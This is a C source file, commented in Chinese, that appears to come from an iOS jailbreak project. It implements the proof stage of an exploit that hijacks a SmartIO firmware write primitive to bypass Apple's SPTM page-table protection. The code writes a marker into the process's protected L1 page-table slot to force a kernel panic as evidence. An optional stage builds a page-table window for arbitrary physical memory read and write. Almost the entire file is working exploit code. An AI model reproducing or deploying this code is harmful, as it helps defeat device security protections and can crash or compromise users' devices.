/*
 * smartio_proof.c — Stage B / C 证明机器（验证专用，2026-09-12 按用户决定重构）
 *
 * 站位约束：只验证 SPTM 绕过是否真实可用，不进入正式越狱 ——
 * 本文件 **绝不调用** libjailbreak_physrw_pte_init，不产生任何持久化；
 * 即便中途失败，重启即净。
 *
 * 阶段语义（闸门 smartio_stage.h）：
 *   1 = A：只读探测
 *   2 = +B：固件写原语机制证明（目标 = carveout 无害 scratch。
 *       注意：carveout 本身 kernel 可写，B 只证明"固件劫持机制能干活"，
 *       不证明 SPTM 被绕过 —— 它是 C 的安全前置，不是替代品）
 *   3 = +C：★ .ips 金标准证明（2026-09-12 用户明确：只要这种 ips）
 *       SC-1 固件把攻击者标记值 0x4141414141414141（bit0=1/bit1=0 = L1 block
 *            描述符，与社区参照 panic 完全同形）写进本进程 pmap 的 L1 空闲槽
 *       SC-2 kernel 侧 physmap 读回一致 —— 固件写落进 SPTM 保护页
 *       SC-3 主动 exit(0) → 内核 pmap_deallocate_all_leaf_tts 清理时撞上
 *            block mapping → panic → 系统生成 .ips，panicString 含
 *            tte=0x4141414141414141 —— 证据由 OS 生成，非自写日志
 *       失败路径：还原槽位为 0，不留痕迹，不 exit。
 *   4 = +C-full：窗口能力展示（MAGIC_PT 自引用 + 窗口任意物理读 + 写闭环）。
 *       在 panic 证明之前执行并完整还原；仅在显式构建时参与。
 *
 * 可选负控制（SMARTIO_NEGCTRL，默认关）：kernel 直写 L1 槽，预期被 SPTM 拦。
 */
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <stdint.h>
#include <stdbool.h>

#include "primitives.h"
#include "translation.h"
#include "info.h"
#include "kernel.h"
#include "pte.h"
#include "physrw_pte.h"
#include "smartio_fw_offsets.h"

extern void    *smartio_fw_kmap_ptr(uint64_t img_off);
extern uint64_t smartio_fw_base(void);
extern int      smartio_fw_write64(uint64_t pa, uint64_t val);
extern void     flush_tlb(void);

#ifndef SMARTIO_NEGCTRL
#define SMARTIO_NEGCTRL 0
#endif

/* .ips 金标准标记值：与社区参照 panic（iPhone12,1 / pmap.c:5036）完全一致。
 * 0x41 = 0b01000001：bit0=1（Valid）、bit1=0（Block）→ level 1 处出现
 * "该是叶子表指针的位置却是 block mapping" → pmap 清理代码主动 panic。 */
#define IPS_MARKER 0x4141414141414141ULL

/* 窗口槽 PTE 原型（与 physrw_pte acquire_window 同形；仅 Stage 4 用） */
#define WIN_PTE(pa) ((pa) | PERM_TO_PTE(PERM_KRW_URW) | PTE_NON_GLOBAL \
                   | PTE_OUTER_SHAREABLE | PTE_LEVEL3_ENTRY)

static const uint64_t kPats[4] = {
	0x4142434445464748ULL,
	0xA5A5A5A5A5A5A5A5ULL,
	0x5A5A5A5A5A5A5A5AULL,
	0x0F1E2D3C4B5A6978ULL,
};

/* ================= Stage B：固件写原语机制证明 =================
 * 目标 = carveout scratch（FW_SCRATCH_OFFSET+0x400：距值槽 4K、探测点 0x300）。
 * 该内存 kernel 本可直接写 —— 所以 B 只验证机制，不验证绕过。 */
#define SB_TEST_OFF (FW_SCRATCH_OFFSET + 0x400)

int smartio_stage_b_run(void)
{
	printf("[silentIO] ===== Stage B：固件写原语机制证明（目标 = carveout 无害 scratch）=====\n");
	uint64_t base = smartio_fw_base();
	if (!base) { printf("[SB] 固件阶段未初始化\n"); return -1; }

	uint64_t pa = base + SB_TEST_OFF;
	volatile uint64_t *km = (volatile uint64_t *)smartio_fw_kmap_ptr(SB_TEST_OFF);
	if (!km) { printf("[SB] kmap 指针不可用\n"); return -1; }

	int pass = 0;
	for (int i = 0; i < 4; i++) {
		uint64_t expect = kPats[i];
		uint64_t pre_map  = *km;
		uint64_t pre_phys = kread64(phystokv(pa));
		int w = smartio_fw_write64(pa, expect);
		uint64_t rb_phys = kread64(phystokv(pa));
		uint64_t rb_map  = *km;
		int ok = (w == 0) && (rb_phys == expect) && (rb_map == expect);
		printf("[SB-%d] fw_write64(PA 0x%llx ← 0x%016llx) -> %s\n",
		       i + 1, (unsigned long long)pa, (unsigned long long)expect,
		       w == 0 ? "执行" : "失败");
		printf("       pre : physmap=0x%016llx  kmap=0x%016llx\n",
		       (unsigned long long)pre_phys, (unsigned long long)pre_map);
		printf("       post: physmap=0x%016llx  kmap=0x%016llx  %s\n",
		       (unsigned long long)rb_phys, (unsigned long long)rb_map,
		       ok ? "✓ 双路读回一致" : "✗ 不一致");
		if (ok) pass++;
	}
	smartio_fw_write64(pa, 0); /* scratch 还原（顺带再跑一次原语） */
	printf("[silentIO] Stage B 结果: %d/4 —— %s\n", pass,
	       pass == 4 ? "固件写原语机制成立 ✓（但这不是绕过证明，继续 C）"
	                 : "机制未验证 ✗ 停止（不进 C）");
	fflush(stdout);
	return pass == 4 ? 0 : -2;
}

/* ================= Stage C：.ips 金标准证明 ================= */
int smartio_stage_c_run(uint64_t carveout_pa, uint64_t carveout_size)
{
	(void)carveout_pa; (void)carveout_size;
	printf("[silentIO] ===== Stage C：SPTM 绕过 .ips 金标准证明 =====\n");

	/* ---- 定位本进程 pmap ---- */
	uint64_t proc = proc_find(getpid());
	if (!proc) { printf("[SC] proc_find 失败\n"); return -1; }
	uint64_t task   = proc_task(proc);
	uint64_t vm_map = kread_ptr(task + koffsetof(task, map));
	uint64_t pmap   = kread_ptr(vm_map + koffsetof(vm_map, pmap));
	if (!pmap) { printf("[SC] pmap 定位失败\n"); return -1; }
	uint64_t ttep_pa = kread64(pmap + koffsetof(pmap, ttep));
	if (!ttep_pa || (ttep_pa & P_PAGE_MASK)) {
		printf("[SC] ttep 异常 0x%llx\n", (unsigned long long)ttep_pa);
		return -1;
	}
	uint64_t ttep_kva = phystokv(ttep_pa);

#if SMARTIO_MAX_STAGE >= 4
	/* ---- Stage 4（显式构建才有）：窗口能力展示，先跑并完整还原 ---- */
	{
		printf("[silentIO] ===== Stage 4：窗口能力展示（可选）=====\n");
		uint64_t l1idx = (MAGIC_PT_ADDRESS & L1_BLOCK_MASK) / L1_BLOCK_SIZE;
		uint64_t l1_slot_pa = ttep_pa + l1idx * 8;
		uint64_t l2idx = (MAGIC_PT_ADDRESS & L2_BLOCK_MASK) / P_PAGE_SIZE;
		uint64_t l3idx = (MAGIC_PT_ADDRESS & P_PAGE_MASK) / 8;
		uint64_t l2_table = 0, l3_table = 0;
		if (kread64(ttep_kva + l1idx * 8) != 0) {
			printf("[S4] MAGIC L1 槽非零，跳过窗口展示\n");
		} else if (kalloc_with_options(&l2_table, P_PAGE_SIZE, KALLOC_OPTION_GLOBAL) != 0
		        || kalloc_with_options(&l3_table, P_PAGE_SIZE, KALLOC_OPTION_GLOBAL) != 0) {
			printf("[S4] kalloc 页表失败，跳过窗口展示\n");
		} else {
			uint64_t l2_pa = kvtophys(l2_table), l3_pa = kvtophys(l3_table);
			if (!l2_pa || !l3_pa) {
				printf("[S4] 页表 PA 解析失败\n");
			} else {
				uint64_t self_entry = WIN_PTE(l3_pa);
				kwrite64(l3_table + l3idx * 8, self_entry);
				kwrite64(l2_table + l2idx * 8, l3_pa | 0x3);
				int w3 = smartio_fw_write64(l1_slot_pa, l2_pa | 0x3);
				volatile uint64_t *winPT = (volatile uint64_t *)MAGIC_PT_ADDRESS;
				if (w3 != 0 || *winPT != self_entry) {
					printf("[S4] 窗口未点亮 (w=%d read=0x%016llx)\n", w3, (unsigned long long)*winPT);
				} else {
					printf("[S4-1] MAGIC_PT 自引用窗口生效 @0x%llx ✓\n", (unsigned long long)MAGIC_PT_ADDRESS);
					uint64_t page_off = FW_VERSION_STRING_VM & ~P_PAGE_MASK;
					uint64_t in_off   = FW_VERSION_STRING_VM & P_PAGE_MASK;
					winPT[2] = WIN_PTE(carveout_pa + page_off);
					flush_tlb();
					const uint8_t *wva = (const uint8_t *)(MAGIC_PT_ADDRESS + 2 * P_PAGE_SIZE + in_off);
					printf("[S4-2] 窗口读版本串页:\n        ");
					for (int i = 0; i < 32; i++)
						printf("%02x%s", wva[i], (i % 16 == 15) ? "\n        " : " ");
					int rd_ok = memcmp(wva, FW_VERSION_STRING_VAL, sizeof(FW_VERSION_STRING_VAL)) == 0;
					printf("[S4-2] 比对: %s\n", rd_ok ? "一致 ✓ 任意物理读成立" : "不一致 ✗");
					if (rd_ok) {
						uint64_t buf = 0;
						if (kalloc_with_options(&buf, P_PAGE_SIZE, KALLOC_OPTION_GLOBAL) == 0) {
							uint64_t buf_pa = kvtophys(buf);
							for (int i = 0; i < 4; i++) kwrite64(buf + i * 8, 0);
							winPT[2] = WIN_PTE(buf_pa & ~P_PAGE_MASK);
							flush_tlb();
							volatile uint64_t *wv = (volatile uint64_t *)
								(MAGIC_PT_ADDRESS + 2 * P_PAGE_SIZE + (buf_pa & P_PAGE_MASK));
							int pass = 0;
							for (int i = 0; i < 4; i++) {
								wv[i] = kPats[i];
								uint64_t rb = kread64(buf + i * 8);
								int o = (rb == kPats[i]);
								printf("[S4-3.%d] 窗口写 PA 0x%llx ← 0x%016llx | kernel 读回 0x%016llx %s\n",
								       i + 1, (unsigned long long)(buf_pa + i * 8),
								       (unsigned long long)kPats[i], (unsigned long long)rb, o ? "✓" : "✗");
								if (o) pass++;
							}
							printf("[S4-3] 任意物理写闭环: %d/4\n", pass);
							winPT[2] = 0;
							flush_tlb();
						}
					}
					winPT[2] = 0;
					flush_tlb();
				}
				/* 还原：撤窗口 + L1 归零 + 清页表自引用 */
				int w4 = smartio_fw_write64(l1_slot_pa, 0);
				uint64_t rb4 = kread64(ttep_kva + l1idx * 8);
				kwrite64(l2_table + l2idx * 8, 0);
				kwrite64(l3_table + l3idx * 8, 0);
				printf("[S4-end] 还原 L1 槽 → readback=0x%016llx %s\n",
				       (unsigned long long)rb4,
				       (w4 == 0 && rb4 == 0) ? "✓" : "✗（重启即净）");
			}
		}
		fflush(stdout);
	}
#endif /* SMARTIO_MAX_STAGE >= 4 */

	/* ---- 选槽：扫描 L1，取最高的全零槽 ----
	 * 范围硬上限 idx<1024（VA<64TB）：用户地址空间上限以下的槽位才保证
	 * 被 pmap_deallocate_all_leaf_tts 遍历到——高索引槽可能落在用户 VA
	 * 上限之外，内核清理若按架构范围截断遍历，panic 将静默不触发。
	 * （commpage 等常驻映射是非零项，会被自动排除；选高位保证写入后
	 *  到进程退出之间硬件从不走这条翻译。） */
	uint64_t l1idx = 0;
	{
		uint64_t nentries = P_PAGE_SIZE / 8;
		if (nentries > 1024) nentries = 1024;
		uint64_t found = 0;
		for (uint64_t i = 0; i < nentries; i++) {
			if (kread64(ttep_kva + i * 8) == 0) { found = 1; l1idx = i; }
		}
		if (!found) { printf("[SC] L1 前 1024 项无全零槽（异常）—— 中止\n"); return -1; }
	}
	uint64_t l1_slot_pa = ttep_pa + l1idx * 8;

	uint64_t pre = kread64(ttep_kva + l1idx * 8);
	printf("[SC-0] pmap=0x%llx ttep_pa=0x%llx L1[%llu] PA=0x%llx（对应用户 VA 0x%llx，现值 0）\n",
	       (unsigned long long)pmap, (unsigned long long)ttep_pa,
	       (unsigned long long)l1idx, (unsigned long long)l1_slot_pa,
	       (unsigned long long)(l1idx * L1_BLOCK_SIZE));

#if SMARTIO_NEGCTRL
	/* 负控制：kernel 直写 SPTM 保护页（预期被拦；有 panic 风险，默认关） */
	printf("[SC-neg] 负控制：kernel kwrite64 直写 L1 槽（实验性，有 panic 风险）\n");
	kwrite64(ttep_kva + l1idx * 8, 0xDEADBEEFDEADBEEFULL);
	uint64_t nrb = kread64(ttep_kva + l1idx * 8);
	printf("[SC-neg] 直写后 readback=0x%016llx %s\n", (unsigned long long)nrb,
	       nrb == 0 ? "（被 SPTM 拦截 ✓ 反衬固件写必要性）" : "（落了？！记录）");
	fflush(stdout);
#endif

	/* ---- SC-1：★ 全链核心 —— 固件把标记值写进 SPTM 保护页 ---- */
	int w = smartio_fw_write64(l1_slot_pa, IPS_MARKER);
	printf("[SC-1] fw_write64(XNU pmap L1[%llu] PA 0x%llx ← 0x%016llx) -> %s\n",
	       (unsigned long long)l1idx, (unsigned long long)l1_slot_pa,
	       (unsigned long long)IPS_MARKER, w == 0 ? "执行" : "失败");

	/* ---- SC-2：kernel 独立路径读回 ---- */
	uint64_t rb1 = kread64(ttep_kva + l1idx * 8);
	int ok = (w == 0) && (rb1 == IPS_MARKER);
	printf("[SC-2] kernel readback(physmap) = 0x%016llx  %s\n",
	       (unsigned long long)rb1,
	       ok ? "✓ 固件写入落进 SPTM 保护页" : "✗ 未落地（将还原槽位并中止）");
	fflush(stdout);

	if (!ok) {
		/* 失败路径：还原，不留痕迹，不 exit（不产生 panic 证据） */
		smartio_fw_write64(l1_slot_pa, 0);
		uint64_t rb2 = kread64(ttep_kva + l1idx * 8);
		printf("[SC-fail] 槽位已还原 → readback=0x%016llx\n", (unsigned long long)rb2);
		printf("[silentIO] Stage C 未通过 —— 不宣称绕过成立\n");
		fflush(stdout);
		return -3;
	}

	/* ---- SC-3：交出证据生成权 —— 退出进程，让内核自己撞上标记值 ---- */
	printf("[SC-3] 接下来 15 秒内可截图本日志；随后进程退出，\n");
	printf("       内核 pmap_deallocate_all_leaf_tts 将发现 L1 block mapping →\n");
	printf("       panic → 系统生成 .ips（panicString 含 tte=0x4141414141414141）\n");
	printf("       .ips 位置：设置 → 隐私与安全性 → 分析与改进 → 分析数据\n");
	printf("               → 名为 panic-YYYY-MM-DD-*.ips 的最新条目\n");
	fflush(stdout);
	for (int s = 15; s > 0; s -= 5) {
		printf("[SC-3] %d 秒后退出进程并触发 panic...\n", s);
		fflush(stdout);
		sleep(5);
	}
	printf("[SC-3] 现在退出。金标准证据由内核生成，再见。\n");
	fflush(stdout);
	exit(0); /* exit → task terminate → pmap 释放 → pmap_deallocate_all_leaf_tts → panic */

	/* 不可达 */
	return 0;
}
